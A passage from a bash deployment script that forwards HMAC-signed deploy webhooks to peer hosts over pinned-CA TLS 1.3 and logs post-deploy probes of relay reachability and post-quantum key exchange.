# per deploy: `host_key resolved=<key>`, `host_key fallback reason=<token>`
# (host_key_fallback_reason), or `host_key abort reason=<key_change|key_lost|inspect_failed|
# key_unverifiable>[ running=<key>][ new=<key> (key_change)][ cause=<fallback token> (key_lost)]`;
# a key_unverifiable abort follows that deploy's resolved= line. `fallback` and `abort` are verbs,
# not values, so a host named soleur-fallback cannot read as a fallback.
log_host_key() {
  logger -t "$LOG_TAG" "host_key $1" || true
}

# Per-host owner-side relay bind (ADR-068 §(a), item 2). SOLEUR_PROXY_BIND is the
# host's OWN private-net IP; it cannot be a fleet-wide Doppler value (two hosts
# would bind each other's address). Resolve from the 10.0.1.0/24 interface.
# Best-effort: empty value keeps the listener fail-closed (createProxyServer.no-bind).
# PROXY_BIND is HOST-ONLY (#12167 PR-E): it is the address the prod container's relay port is PUBLISHED on
# (`-p "${RELAY_PUBLISH_BIND:-127.0.0.1}:8443:8443"`). The container itself binds 0.0.0.0 (a literal): the host's 10.0.1.x does not exist
# inside the default bridge netns, so handing it to the container as SOLEUR_PROXY_BIND failed listen with EADDRNOTAVAIL.
# The match is anchored on `inet 10.0.1.x/` (as `ip -o` prints it): an unanchored grep read 10.0.1.5 out of an interface
# at 210.0.1.5 (or 110.0.1.5) listed before the real address.
resolve_proxy_bind() {
  if [[ -n "${SOLEUR_PROXY_BIND_OVERRIDE:-}" ]]; then
    printf '%s' "$SOLEUR_PROXY_BIND_OVERRIDE"
    return 0
  fi
  local ip
  ip=$(ip -4 -o addr show 2>/dev/null | sed -n 's/.*inet \(10\.0\.1\.[0-9]\{1,3\}\)\/.*/\1/p' | head -1 || true)
  if [[ -n "$ip" ]]; then
    printf '%s' "$ip"
    return 0
  fi
  return 1
}
PROXY_BIND="$(resolve_proxy_bind || true)"
readonly PROXY_BIND

# The address the prod container's relay port is PUBLISHED on (#12167 PR-E): the private IP only when the host can bind it even if the
# NIC address is late. The Hetzner private NIC is a post-boot hot attach and nothing orders docker.service after it, so after a reboot a
# publish on a not-yet-configured IP fails the WHOLE container start (80/443/3000 too). `net.ipv4.ip_nonlocal_bind=1` (shipped by its
# own change) lets docker-proxy bind that address anyway, with the source IP preserved. Until the sysctl is EXACTLY 1 (or if the read
# fails) the publish stays on loopback (unreachable by peers, today's behaviour) and one closed-grammar line says so. Prints the
# address (empty = loopback fallback in the `-p` expansion); NEVER fails, so it can never fail a deploy.
resolve_publish_ip() {
  local nonlocal
  nonlocal=$(sysctl -n net.ipv4.ip_nonlocal_bind 2>/dev/null) || nonlocal=""
  if [[ -z "$PROXY_BIND" ]]; then
    return 0
  fi
  if [[ "$nonlocal" == "1" ]]; then
    printf '%s' "$PROXY_BIND"
    return 0
  fi
  logger -t "$LOG_TAG" "relay_publish degraded=nonlocal_bind_unset"
  return 0
}

# 2-host deploy fan-out (#5274 Phase 3, ADR-068 "deploy fan-out" amendment).
# After the receiving host's OWN prod swap succeeds, forward the SAME deploy to
# every PEER web host over the private net, so one webhook trigger delivers the
# container to BOTH hosts. DORMANT at the single-host state: SOLEUR_DEPLOY_PEERS is
# unset (the /hooks/deploy payload omits it until the release workflow renders the
# peer list) or lists only this host → no-op → the deploy path is byte-identical to
# pre-#5274. The non-self peer set is computed FIRST, so a self-only or blank list
# returns 0 before the CA check or any secret read (#14081 PR 2a, CTO C12).
# Loop-prevention: peers receive on /hooks/deploy-peer, which does NOT
# pass SOLEUR_DEPLOY_PEERS, so a peer never re-fans (A→B never triggers B→A).
# Transport (#14081 PR 2a, ADR-346): each peer is dialed at https://<peer>:9443 (the
# peer's stunnel terminator) with --proto/--proto-redir =https, --tlsv1.3 and
# --cacert <webhook CA file>, never http:// or :9000: curl verifies against the
# pinned CA file (curl's compiled-in CA dir may also apply; public CAs cannot
# issue RFC1918 IP SANs). The CA file
# (SOLEUR_WEBHOOK_TLS_CA_FILE, default /etc/soleur/webhook-tls-ca.pem) must be a
# readable regular file, not a symlink; it is checked once, BEFORE the secret is
# read, so a run that cannot send never loads the HMAC key (returns 1 and logs
# "webhook TLS CA unavailable"). A peer that is not accepted logs its HTTP code,
# curl_rc and class=http|tls_error|unreachable.
# Re-signs with the SHARED webhook_deploy_secret read from hooks.json (root:deploy
# 0640; ci-deploy runs as the deploy user) — no new secret. Fire-and-forget like
# /hooks/deploy: a 202 means the peer ACCEPTED the trigger; per-host deploy SUCCESS
# is soak-verified via the peer's deploy-status over the private net (AC5). Returns
# non-zero if ANY peer forward was not accepted (folded into the deploy-status reason
# so the release workflow surfaces "web-1 ok, web-2 down" without SSH).
fan_out_to_peers() {
  local peers_csv="${SOLEUR_DEPLOY_PEERS:-}"
  [[ -n "$peers_csv" ]] || return 0

  local self_ips peer _peer_arr
  local -a _targets=()
  self_ips=" $(ip -4 -o addr show 2>/dev/null | awk '{print $4}' | cut -d/ -f1 | tr '\n' ' ') "
  IFS=',' read -ra _peer_arr <<< "$peers_csv"
  for peer in "${_peer_arr[@]}"; do
    peer="${peer//[[:space:]]/}"
    [[ -n "$peer" ]] || continue
    [[ "$self_ips" == *" $peer "* ]] && continue # never forward to self
    _targets+=("$peer")
  done
  [[ "${#_targets[@]}" -gt 0 ]] || return 0 # self-only / blank list: no-op, as the header promises

  # #14081 PR 2a: peers are dialed over TLS 1.3; curl verifies against the pinned CA file (curl's compiled-in CA dir may
  # also apply; public CAs cannot issue RFC1918 IP SANs). Checked once, before the secret is read, so a run that cannot
  # send never loads the HMAC key.
  local ca_file="${SOLEUR_WEBHOOK_TLS_CA_FILE:-/etc/soleur/webhook-tls-ca.pem}"
  if [[ ! -f "$ca_file" || ! -r "$ca_file" || -L "$ca_file" ]]; then
    logger -t "$LOG_TAG" "FANOUT: webhook TLS CA unavailable ($ca_file) — cannot forward to peers"
    return 1
  fi

  local hooks_file="${SOLEUR_HOOKS_JSON:-/etc/webhook/hooks.json}"
  local secret
  # Sign with the secret of the FIRST `payload-hmac-sha256` match under the deploy-peer rule's trigger-rule. A
  # single `match` carries one; the rotation's two-secret window will render an `or` of two such matches (the
  # current secret first, the next second: an ordering the template slice must pin with a render test), so a read
  # of `.match.secret` alone would return null there and fan-out would refuse to forward. Only that first HMAC
  # match decides: if its secret is empty, null, absent or not a string the function refuses below, and a later
  # match is never a fallback. Matches of any other type are ignored even if they carry a `secret` key, and the
  # read is scoped to id=="deploy-peer" (another hook's secret is never read).
  secret=$(jq -r '[.[] | select(.id=="deploy-peer") | .["trigger-rule"] | .. | objects | select(.type=="payload-hmac-sha256")] | first | .secret | select(type=="string")' \
    "$hooks_file" 2>/dev/null || true)
  if [[ -z "$secret" || "$secret" == "null" ]]; then
    logger -t "$LOG_TAG" "FANOUT: webhook secret unavailable ($hooks_file) — cannot forward to peers"
    return 1
  fi

  local payload sig
  payload=$(jq -cn --arg cmd "${SSH_ORIGINAL_COMMAND:-}" '{command:$cmd}')
  # The key rides the python3 child's ENVIRONMENT only (owner-only /proc/<pid>/environ), never argv.
  sig=$(printf '%s' "$payload" | HMAC_KEY="$secret" python3 -I -c 'import hashlib,hmac,os,sys;k=os.environb.get(b"HMAC_KEY");k or sys.exit(1);sys.stdout.write(hmac.new(k,sys.stdin.buffer.read(),hashlib.sha256).hexdigest())') || sig=""
  if [[ ! "$sig" =~ ^[0-9a-f]{64}$ ]]; then
    logger -t "$LOG_TAG" "FANOUT: could not compute the request signature (python3 unavailable or the signer failed) — not forwarding an unsigned request"
    return 1
  fi

  local rc=0 code crc cls
  for peer in "${_targets[@]}"; do
    # The HMAC SIGNATURE header goes in on curl's stdin config channel, never its argv
    # (/proc/<pid>/cmdline and `ps` are readable by every local user; lint Rule E, #9597).
    # The shared secret is likewise environment-only (see the signer above). The HTTP code and
    # curl's rc are captured apart (CTO C14): a status line is the peer's verdict even if curl then failed.
    crc=0
    code=$(curl --disable --noproxy '*' -s -o /dev/null -w '%{http_code}' --max-time 30 \
      --proto '=https' --proto-redir '=https' --tlsv1.3 --cacert "$ca_file" \
      -X POST "https://${peer}:9443/hooks/deploy-peer" \
      -H "Content-Type: application/json" \
      --config - \
      --data-binary "$payload" \
      < <(printf 'header = "X-Signature-256: sha256=%s"\n' "$sig") 2>/dev/null) || crc=$?
    [[ "$code" =~ ^[0-9]{3}$ ]] || code="000"
    if [[ "$code" == "202" ]]; then
      # The status line is the peer's verdict: a 202 is accepted even if curl then failed (rc 28/56).
      logger -t "$LOG_TAG" "FANOUT: peer $peer accepted deploy (HTTP $code) via=https:9443"
      continue
    fi
    if [[ "$code" != "000" ]]; then
      cls=http
    else
      case "$crc" in
        35|51|58|59|60|66|77|83|90|91) cls=tls_error ;;
        *) cls=unreachable ;;
      esac
    fi
    logger -t "$LOG_TAG" "FANOUT: peer $peer NOT accepted (HTTP $code curl_rc=$crc class=$cls) — deploy-status will surface per-host state"
    rc=1
  done
  return "$rc"
}

# Session-relay peer probe (#12167 PR-E). After THIS host's prod swap, dial every OTHER roster peer's relay port from INSIDE the app
# container (the path a real proxied session takes: bridge -> host SNAT -> private net -> the peer's published :8443 -> its
# source-address allowlist) and print one closed-grammar journal line per peer (journald -> Vector -> Better Stack):
#   relay_peer_probe peer=<10.0.1.x> result=ok|refused|timeout|tls|denied
#   relay_peer_probe peer=<10.0.1.x> skipped=exec_failed        (the exec failed, was killed, or printed anything else)
#   relay_peer_probe skipped=no_bind|no_roster|no_peers         (nothing to dial, said once)
# ok = TLS verified against the pinned PROXY_TLS_CERT and the peer held the WebSocket upgrade open; denied = it closed right after the
# upgrade (its SOLEUR_PROXY_PEER_ALLOWLIST does not carry this host's source address); refused = nothing listening / unreachable / not
# a relay; tls = the handshake or the certificate pin failed; timeout = no answer in time. Peers come from SOLEUR_HOST_ROSTER in the
# prd env file (the same roster the app dials with, present on a peer-received deploy too, unlike SOLEUR_DEPLOY_PEERS), only values
# shaped 10.0.1.x, never this host. BEST-EFFORT: bounded by `timeout`, never fails the deploy (the call site ends in `|| true`), and
# carries no secret (no token, no cert bytes: the cert is read from the container's own env by the script, never put on an argv or a
# log line) and none of the probe's output (only the validated enum token is logged).
# The script is plain `node -e` source (the image is node; single quotes inside it are forbidden, it lives in a '...' literal).
readonly RELAY_PROBE_JS='
const tls=require("node:tls"),crypto=require("node:crypto");
const host=process.env.RELAY_PROBE_PEER,port=Number(process.env.RELAY_PROBE_PORT);
const norm=(v)=>{let s=(v||"").trim();if(s.indexOf("\n")<0&&s.indexOf("\\n")>=0)s=s.split("\\r\\n").join("\n").split("\\n").join("\n").trim();return s};
const tlv=(b,o,lim)=>{const L=lim===undefined?b.length:lim;if(o<0||o>=L||L>b.length)return null;const t=b[o];let p=o+1;if(p>=L)return null;let l=b[p++];if(l&128){const n=l&127;if(!n||n>4||n>L-p)return null;l=0;for(let i=0;i<n;i++)l=l*256+b[p++];}if(l>L-p)return null;return{t,s:p,e:p+l};};
const normSubj=(s)=>String(s||"").trim().replace(/\s+/g," ").toLowerCase();
const leafOk=(raw)=>{const c=tlv(raw,0,raw.length);if(!c||c.t!==48)return false;const tb=tlv(raw,c.s,c.e);if(!tb||tb.t!==48)return false;let ok=false,p=tb.s;while(p<tb.e){const f=tlv(raw,p,tb.e);if(!f)return false;p=f.e;if(f.t!==163)continue;const es=tlv(raw,f.s,f.e);if(!es||es.t!==48||es.e!==f.e)return false;let ep=es.s;while(ep<es.e){const ex=tlv(raw,ep,es.e);if(!ex||ex.t!==48)return false;ep=ex.e;const oid=tlv(raw,ex.s,ex.e);if(!oid||oid.t!==6)return false;let nx=tlv(raw,oid.e,ex.e);if(!nx)return false;if(nx.t===1)nx=tlv(raw,nx.e,ex.e);if(!nx||nx.t!==4||nx.e!==ex.e)return false;if(oid.e-oid.s===3&&raw[oid.s]===85&&raw[oid.s+1]===29){if(raw[oid.s+2]===19){const bc=tlv(raw,nx.s,nx.e);if(!bc||bc.t!==48||bc.e!==nx.e)return false;if(bc.s===bc.e)ok=true;else{const f0=tlv(raw,bc.s,bc.e);if(f0&&f0.e===bc.e&&f0.t===1&&f0.e-f0.s===1&&raw[f0.s]===0)ok=true;else return false;}}else if(raw[oid.s+2]===15){const ku=tlv(raw,nx.s,nx.e);if(!ku||ku.t!==3||ku.e!==nx.e)return false;const bl=ku.e-ku.s;if(bl<1||raw[ku.s]>7)return false;if(bl>=2&&(bl>2||raw[ku.s]<=2)&&(raw[ku.s+1]&4))return false;}}}}return ok;};
const primary=norm(process.env.PROXY_TLS_CERT);
const ca=[];
if(primary){
  ca.push(primary);
  const also=norm(process.env.PROXY_TLS_CA_ACCEPT_ALSO);
  if(also){
    const h="-----"+"BEGIN ";
    const c1=also.split(h+"CERTIFICATE-----").length-1;
    const c2=also.split(h).length-1;
    if(c1===1&&c2===1&&also.indexOf("PRIVATE KEY")<0){
      try{
        const x=new crypto.X509Certificate(also);
        let subjCollision=false;
        try{const px=new crypto.X509Certificate(primary);if(px.fingerprint256!==x.fingerprint256&&normSubj(px.subject)===normSubj(x.subject))subjCollision=true;}catch{}
        if(!x.ca&&leafOk(x.raw)&&!subjCollision)ca.push(x.toString().trim());
      }catch{}
    }
  }
}
let done=false,up=false,sock=null,buf=Buffer.alloc(0),hdr=-1;
const fin=(r)=>{if(done)return;done=true;process.stdout.write(r);process.exit(0)};
const verdict=()=>fin(buf.length>hdr+4&&buf[hdr+4]===0x88?"denied":"ok");
setTimeout(()=>fin("timeout"),Number(process.env.RELAY_PROBE_TIMEOUT_MS)||4000);
if(process.env["NODE_TLS_"+"REJECT_UNAUTHORIZED"]==="0"||!primary)fin("tls");
else{
try{
sock=tls.connect({host,port,ca,rejectUnauthorized:true,minVersion:"TLSv1.3"});
}catch{fin("tls");return;}
sock.on("secureConnect",()=>{up=true;sock.write("GET /ws-proxy HTTP/1.1\r\nHost: "+host+"\r\nConnection: Upgrade\r\nUpgrade: websocket\r\nSec-WebSocket-Version: 13\r\nSec-WebSocket-Key: "+crypto.randomBytes(16).toString("base64")+"\r\n\r\n")});
sock.on("data",(d)=>{buf=Buffer.concat([buf,d]);if(hdr>=0)return;hdr=buf.indexOf("\r\n\r\n");if(hdr<0)return;if(!/^HTTP\/1\.1 101 /.test(buf.subarray(0,hdr).toString("latin1")))return fin("refused");setTimeout(verdict,700)});
sock.on("close",()=>{if(hdr>=0)verdict();else fin(up?"refused":"tls")});
sock.on("error",(e)=>{const c=e&&e.code;fin(up||c==="ECONNREFUSED"||c==="EHOSTUNREACH"||c==="ENETUNREACH"?"refused":c==="ETIMEDOUT"?"timeout":"tls")});
}
'
# Shared peer-roster resolver for relay_peer_probe and pqc_peer_kex_probe (#13769).
# Emits ZERO logger lines (PE-9 contract: each caller owns its closed-grammar skip line).
# Populates RELAY_PEERS array (returns 0) or sets RELAY_PEERS_SKIP=no_bind|no_roster|no_peers (returns 1).
resolve_relay_peers() {
  local roster peer
  local -A seen=()
  RELAY_PEERS=()
  RELAY_PEERS_SKIP=""
  if [[ -z "${PROXY_BIND:-}" ]]; then
    RELAY_PEERS_SKIP="no_bind"
    return 1
  fi
  roster=$(sed -n 's/^SOLEUR_HOST_ROSTER=//p' "${ENV_FILE:-/dev/null}" 2>/dev/null | tail -n 1 || true)
  if [[ -z "$roster" ]]; then
    RELAY_PEERS_SKIP="no_roster"
    return 1
  fi
  while IFS= read -r peer; do
    [[ "$peer" =~ ^10\.0\.1\.[0-9]{1,3}$ ]] || continue
    [[ "$peer" == "$PROXY_BIND" ]] && continue
    [[ -n "${seen[$peer]-}" ]] && continue
    seen["$peer"]=1
    RELAY_PEERS+=("$peer")
  done < <(jq -r 'if type == "object" then .[] | strings else empty end' <<<"$roster" 2>/dev/null || true)
  if [[ "${#RELAY_PEERS[@]}" -eq 0 ]]; then
    RELAY_PEERS_SKIP="no_peers"
    return 1
  fi
  return 0
}

relay_peer_probe() {
  local peer out res
  local -a RELAY_PEERS=()
  local RELAY_PEERS_SKIP=""
  if ! resolve_relay_peers; then
    case "$RELAY_PEERS_SKIP" in
      no_bind) logger -t "$LOG_TAG" "relay_peer_probe skipped=no_bind" ;;
      no_roster) logger -t "$LOG_TAG" "relay_peer_probe skipped=no_roster" ;;
      *) logger -t "$LOG_TAG" "relay_peer_probe skipped=no_peers" ;;
    esac
    return 0
  fi
  for peer in "${RELAY_PEERS[@]}"; do
    out=$(timeout 8 docker exec -e RELAY_PROBE_PEER="$peer" -e RELAY_PROBE_PORT=8443 soleur-web-platform node -e "$RELAY_PROBE_JS" 2>/dev/null) || out=""
    res=""
    case "$out" in
      ok) res=ok ;;
      refused) res=refused ;;
      timeout) res=timeout ;;
      tls) res=tls ;;
      denied) res=denied ;;
    esac
    if [[ -n "$res" ]]; then
      logger -t "$LOG_TAG" "relay_peer_probe peer=$peer result=$res"
    else
      logger -t "$LOG_TAG" "relay_peer_probe peer=$peer skipped=exec_failed"
    fi
  done
  return 0
}

# Post-swap peer TLS 1.3 / ML-KEM KEX telemetry (#13769, ADR-343, CTO T2 AMENDED).
# Separate from relay_peer_probe so wrr_peer_judge / cf-lb-overlay.yml stays untouched.
# Single docker exec per peer probes both :8443 and :8445 in parallel; strict ADR-323 closed-format
# validation rejects metacharacters and 64-hex secret tokens. Single quotes forbidden inside '...'.
readonly PQC_PEER_KEX_JS='
const tls=require("node:tls"),crypto=require("node:crypto");
const host=process.env.PQC_PEER_KEX_PEER;
const timeoutMs=Number(process.env.PQC_PEER_KEX_TIMEOUT_MS)||3000;
const norm=(v)=>{let s=(v||"").trim();if(s.indexOf("\n")<0&&s.indexOf("\\n")>=0)s=s.split("\\r\\n").join("\n").split("\\n").join("\n").trim();return s};
const tlv=(b,o,lim)=>{const L=lim===undefined?b.length:lim;if(o<0||o>=L||L>b.length)return null;const t=b[o];let p=o+1;if(p>=L)return null;let l=b[p++];if(l&128){const n=l&127;if(!n||n>4||n>L-p)return null;l=0;for(let i=0;i<n;i++)l=l*256+b[p++];}if(l>L-p)return null;return{t,s:p,e:p+l};};
const normSubj=(s)=>String(s||"").trim().replace(/\s+/g," ").toLowerCase();
const leafOk=(raw)=>{const c=tlv(raw,0,raw.length);if(!c||c.t!==48)return false;const tb=tlv(raw,c.s,c.e);if(!tb||tb.t!==48)return false;let ok=false,p=tb.s;while(p<tb.e){const f=tlv(raw,p,tb.e);if(!f)return false;p=f.e;if(f.t!==163)continue;const es=tlv(raw,f.s,f.e);if(!es||es.t!==48||es.e!==f.e)return false;let ep=es.s;while(ep<es.e){const ex=tlv(raw,ep,es.e);if(!ex||ex.t!==48)return false;ep=ex.e;const oid=tlv(raw,ex.s,ex.e);if(!oid||oid.t!==6)return false;let nx=tlv(raw,oid.e,ex.e);if(!nx)return false;if(nx.t===1)nx=tlv(raw,nx.e,ex.e);if(!nx||nx.t!==4||nx.e!==ex.e)return false;if(oid.e-oid.s===3&&raw[oid.s]===85&&raw[oid.s+1]===29){if(raw[oid.s+2]===19){const bc=tlv(raw,nx.s,nx.e);if(!bc||bc.t!==48||bc.e!==nx.e)return false;if(bc.s===bc.e)ok=true;else{const f0=tlv(raw,bc.s,bc.e);if(f0&&f0.e===bc.e&&f0.t===1&&f0.e-f0.s===1&&raw[f0.s]===0)ok=true;else return false;}}else if(raw[oid.s+2]===15){const ku=tlv(raw,nx.s,nx.e);if(!ku||ku.t!==3||ku.e!==nx.e)return false;const bl=ku.e-ku.s;if(bl<1||raw[ku.s]>7)return false;if(bl>=2&&(bl>2||raw[ku.s]<=2)&&(raw[ku.s+1]&4))return false;}}}}return ok;};
const primary=norm(process.env.PROXY_TLS_CERT);
const ca=[];
if(primary){
  ca.push(primary);
  const also=norm(process.env.PROXY_TLS_CA_ACCEPT_ALSO);
  if(also){
    const h="-----"+"BEGIN ";
    const c1=also.split(h+"CERTIFICATE-----").length-1;
    const c2=also.split(h).length-1;
    if(c1===1&&c2===1&&also.indexOf("PRIVATE KEY")<0){
      try{
        const x=new crypto.X509Certificate(also);
        let subjCollision=false;
        try{const px=new crypto.X509Certificate(primary);if(px.fingerprint256!==x.fingerprint256&&normSubj(px.subject)===normSubj(x.subject))subjCollision=true;}catch{}
        if(!x.ca&&leafOk(x.raw)&&!subjCollision)ca.push(x.toString().trim());
      }catch{}
    }
  }
}
function probe(port){
  return new Promise((resolve)=>{
    if(process.env["NODE_TLS_"+"REJECT_UNAUTHORIZED"]==="0"||!primary){resolve(port+" none none error");return;}
    let done=false;
    let t=null;
    const fin=(line)=>{if(done)return;done=true;if(t)clearTimeout(t);resolve(line);};
    let sock;
    try{
      sock=tls.connect({host,port,ca,rejectUnauthorized:true,minVersion:"TLSv1.3"});
    }catch{
      fin(port+" none none error");
      return;
    }
    t=setTimeout(()=>{try{sock.destroy();}catch{}fin(port+" none none error");},timeoutMs);
    sock.once("secureConnect",()=>{
      const proto=sock.getProtocol()||"none";
      const info=sock.getEphemeralKeyInfo();
      const kex=info&&typeof info==="object"&&typeof info.name==="string"&&info.name.length>0?info.name:"unknown";
      try{sock.end();}catch{}
      fin(port+" "+proto+" "+kex+" ok");
    });
    sock.once("error",()=>{fin(port+" none none error");});
    sock.once("close",()=>{fin(port+" none none error");});
  });
}
Promise.all([probe(8443),probe(8445)]).then((lines)=>{process.stdout.write(lines.join("\n")+"\n");process.exit(0);});
'
pqc_peer_kex_probe() {
  local peer out line p_port p_tls p_kex p_res p_extra v_tls v_kex v_res
  local -a RELAY_PEERS=()
  local RELAY_PEERS_SKIP=""
  if ! resolve_relay_peers; then
    case "$RELAY_PEERS_SKIP" in
      no_bind) logger -t "$LOG_TAG" "pqc_peer_kex_probe skipped=no_bind" ;;
      no_roster) logger -t "$LOG_TAG" "pqc_peer_kex_probe skipped=no_roster" ;;
      *) logger -t "$LOG_TAG" "pqc_peer_kex_probe skipped=no_peers" ;;
    esac
    return 0
  fi
  for peer in "${RELAY_PEERS[@]}"; do
    out=$(timeout 8 docker exec -e PQC_PEER_KEX_PEER="$peer" soleur-web-platform node -e "$PQC_PEER_KEX_JS" 2>/dev/null) || out=""
    local seen_8443=0 seen_8445=0
    while IFS=' ' read -r p_port p_tls p_kex p_res p_extra; do
      [[ "$p_port" == "8443" || "$p_port" == "8445" ]] || continue
      if [[ "$p_port" == "8443" ]]; then
        [[ "$seen_8443" -eq 0 ]] || continue
        seen_8443=1
      else
        [[ "$seen_8445" -eq 0 ]] || continue
        seen_8445=1
      fi
      if [[ -n "${p_extra:-}" ]]; then
        logger -t "$LOG_TAG" "pqc_peer_kex_probe peer=$peer port=$p_port skipped=exec_failed"
        continue
      fi
      v_tls=""
      case "$p_tls" in
        TLSv1.3|TLSv1.2|none) v_tls="$p_tls" ;;
      esac
      v_res=""
      case "$p_res" in
        ok|error) v_res="$p_res" ;;
      esac
      if [[ -z "$v_tls" || -z "$v_res" ]]; then
        logger -t "$LOG_TAG" "pqc_peer_kex_probe peer=$peer port=$p_port skipped=exec_failed"
        continue
      fi
      if [[ "$p_kex" =~ ^[A-Za-z0-9_-]{1,32}$ ]]; then
        v_kex="$p_kex"
      else
        v_kex="unknown"
      fi
      logger -t "$LOG_TAG" "pqc_peer_kex_probe peer=$peer port=$p_port tls=$v_tls kex=$v_kex result=$v_res"
    done <<<"$out"
    [[ "$seen_8443" -eq 0 ]] && logger -t "$LOG_TAG" "pqc_peer_kex_probe peer=$peer port=8443 skipped=exec_failed"
    [[ "$seen_8445" -eq 0 ]] && logger -t "$LOG_TAG" "pqc_peer_kex_probe peer=$peer port=8445 skipped=exec_failed"
  done
  return 0
}

# Post-swap web-container -> dedicated Inngest stunnel4 (10.0.1.40:8443) TLS 1.3 / ML-KEM KEX probe (#13778, CTO T6).
# Bounded, non-blocking (`|| true` at call site), ADR-323 strict closed-format validation. Single quotes forbidden inside '...'.
readonly PQC_INNGEST_KEX_JS='
const tls=require("node:tls"),fs=require("node:fs");
const host=process.env.PQC_INNGEST_KEX_HOST||"10.0.1.40";
const port=Number(process.env.PQC_INNGEST_KEX_PORT)||8443;
const timeoutMs=Number(process.env.PQC_INNGEST_KEX_TIMEOUT_MS)||3000;
const expectedCa=process.env.PQC_INNGEST_KEX_EXPECTED_CA||"/etc/soleur/inngest-ca.pem";
let done=false,t=null,sock=null;
const fin=(line)=>{if(done)return;done=true;if(t)clearTimeout(t);process.stdout.write(line+"\n");process.exit(0);};
if(process.env["NODE_TLS_"+"REJECT_UNAUTHORIZED"]==="0"||process.env.NODE_EXTRA_CA_CERTS!==expectedCa){fin("none none error");}
let ca="";
try{ca=fs.readFileSync(expectedCa,"utf8").trim();}catch{fin("none none error");}
if(!ca||ca.indexOf("-----"+"BEGIN CERTIFICATE-----")<0){fin("none none error");}
try{
  sock=tls.connect({host,port,ca,rejectUnauthorized:true,minVersion:"TLSv1.3"});
}catch{
  fin("none none error");
}
t=setTimeout(()=>{try{sock.destroy();}catch{}fin("none none error");},timeoutMs);
sock.once("secureConnect",()=>{
  const proto=sock.getProtocol()||"none";
  const info=sock.getEphemeralKeyInfo();
  const kex=info&&typeof info==="object"&&typeof info.name==="string"&&info.name.length>0?info.name:"unknown";
  try{sock.end();}catch{}
  fin(proto+" "+kex+" ok");
});
sock.once("error",()=>{fin("none none error");});
sock.once("close",()=>{fin("none none error");});
'
pqc_inngest_kex_probe() {
  local out p_tls p_kex p_res p_extra v_tls v_kex v_res
  if [[ "${INNGEST_BASE_URL_RESOLVED:-}" != "https://10.0.1.40:8443" ]]; then
    logger -t "$LOG_TAG" "pqc_inngest_kex_probe target=10.0.1.40 port=8443 skipped=http_mode"
    return 0
  fi
  out=$(timeout 8 docker exec -e PQC_INNGEST_KEX_PROBE=1 soleur-web-platform node -e "$PQC_INNGEST_KEX_JS" 2>/dev/null) || out=""
  if [[ -z "$out" || "$out" == *$'\n'* ]]; then
    logger -t "$LOG_TAG" "pqc_inngest_kex_probe target=10.0.1.40 port=8443 skipped=exec_failed"
    return 0
  fi
  p_tls=""; p_kex=""; p_res=""; p_extra=""
  IFS=' ' read -r p_tls p_kex p_res p_extra <<<"$out"
  if [[ -n "${p_extra:-}" ]]; then
    logger -t "$LOG_TAG" "pqc_inngest_kex_probe target=10.0.1.40 port=8443 skipped=exec_failed"
    return 0
  fi
  v_tls=""
  case "$p_tls" in
    TLSv1.3|TLSv1.2|none) v_tls="$p_tls" ;;
  esac
  v_res=""
  case "$p_res" in
    ok|error) v_res="$p_res" ;;
  esac
  if [[ -z "$v_tls" || -z "$v_res" ]]; then
    logger -t "$LOG_TAG" "pqc_inngest_kex_probe target=10.0.1.40 port=8443 skipped=exec_failed"
    return 0
  fi
  if [[ "$p_kex" =~ ^[A-Za-z0-9._-]{1,32}$ ]]; then
    v_kex="$p_kex"
  else
    v_kex="unknown"
  fi
  logger -t "$LOG_TAG" "pqc_inngest_kex_probe target=10.0.1.40 port=8443 tls=$v_tls kex=$v_kex result=$v_res"
  return 0
}

# Post-swap container runtime + OpenSSL + OpenSSH ML-KEM + origin-TLS capability telemetry (#13769, ADR-343).
# Bounded, non-blocking (`|| true` at call site), ADR-280 loopback curl (`--disable --noproxy '*'`),
# ADR-323 strict closed-format validation on every field.
pqc_runtime_probe() {
  local out line1 line2 line3 raw_node raw_openssl raw_ssh_ver raw_ssh_mlkem
  local v_node="unknown" v_openssl="unknown" v_ssh_ver="unknown" v_ssh_mlkem="unknown" v_origin_kex="unknown"
  out=$(timeout 8 docker exec -e PQC_RUNTIME_PROBE=1 soleur-web-platform sh -c 'node -p "process.version + \" \" + process.versions.openssl"; ssh -V 2>&1 | head -n 1; if ssh -Q kex 2>/dev/null | grep -x "mlkem768x25519-sha256" >/dev/null; then echo yes; else echo no; fi' 2>/dev/null) || out=""
  line1=$(printf '%s\n' "$out" | sed -n '1p')
  line2=$(printf '%s\n' "$out" | sed -n '2p')
  line3=$(printf '%s\n' "$out" | sed -n '3p')
  read -r raw_node raw_openssl _ <<<"$line1"
  [[ "${raw_node:-}" =~ ^v[0-9]+\.[0-9]+\.[0-9]+$ ]] && v_node="$raw_node"
  [[ "${raw_openssl:-}" =~ ^[0-9]+\.[0-9]+\.[0-9]+([a-z]|\+[a-z0-9]+)?$ ]] && v_openssl="$raw_openssl"
  raw_ssh_ver=$(printf '%s' "$line2" | grep -oE 'OpenSSH_[0-9]+\.[0-9]+p[0-9]+' | head -n 1 || true)
  [[ -n "${raw_ssh_ver:-}" ]] && v_ssh_ver="$raw_ssh_ver"
  raw_ssh_mlkem=$(printf '%s' "$line3" | tr -d '[:space:]')
  case "$raw_ssh_mlkem" in
    no|yes) v_ssh_mlkem="$raw_ssh_mlkem" ;;
  esac

  local poll_max="${PQC_METRICS_POLL_MAX:-5}"
  local poll_interval="${PQC_METRICS_POLL_INTERVAL_S:-1}"
  [[ "$poll_max" =~ ^[1-9][0-9]*$ ]] || poll_max=5
  [[ "$poll_interval" =~ ^[0-9]+$ ]] || poll_interval=1
  local i metrics_body curl_rc raw_kex
  for (( i = 1; i <= poll_max; i++ )); do
    curl_rc=0
    metrics_body=$(curl --disable --noproxy '*' -fsS --max-time 3 http://127.0.0.1:3000/internal/metrics 2>/dev/null) || curl_rc=$?
    if [[ "$curl_rc" -eq 0 ]]; then
      raw_kex=$(jq -r '.origin_tls_kex_cap // empty' <<<"$metrics_body" 2>/dev/null || true)
      if [[ "$raw_kex" == "pending" ]]; then
        v_origin_kex="pending"
        if [[ "$i" -lt "$poll_max" && "$poll_interval" -gt 0 ]]; then
          sleep "$poll_interval"
        fi
        continue
      fi
      if [[ "$raw_kex" =~ ^[A-Za-z0-9_-]{1,32}$ ]]; then
        v_origin_kex="$raw_kex"
      else
        v_origin_kex="unknown"
      fi
      break
    fi
    if [[ "$i" -lt "$poll_max" && "$poll_interval" -gt 0 ]]; then
      sleep "$poll_interval"
    fi
  done

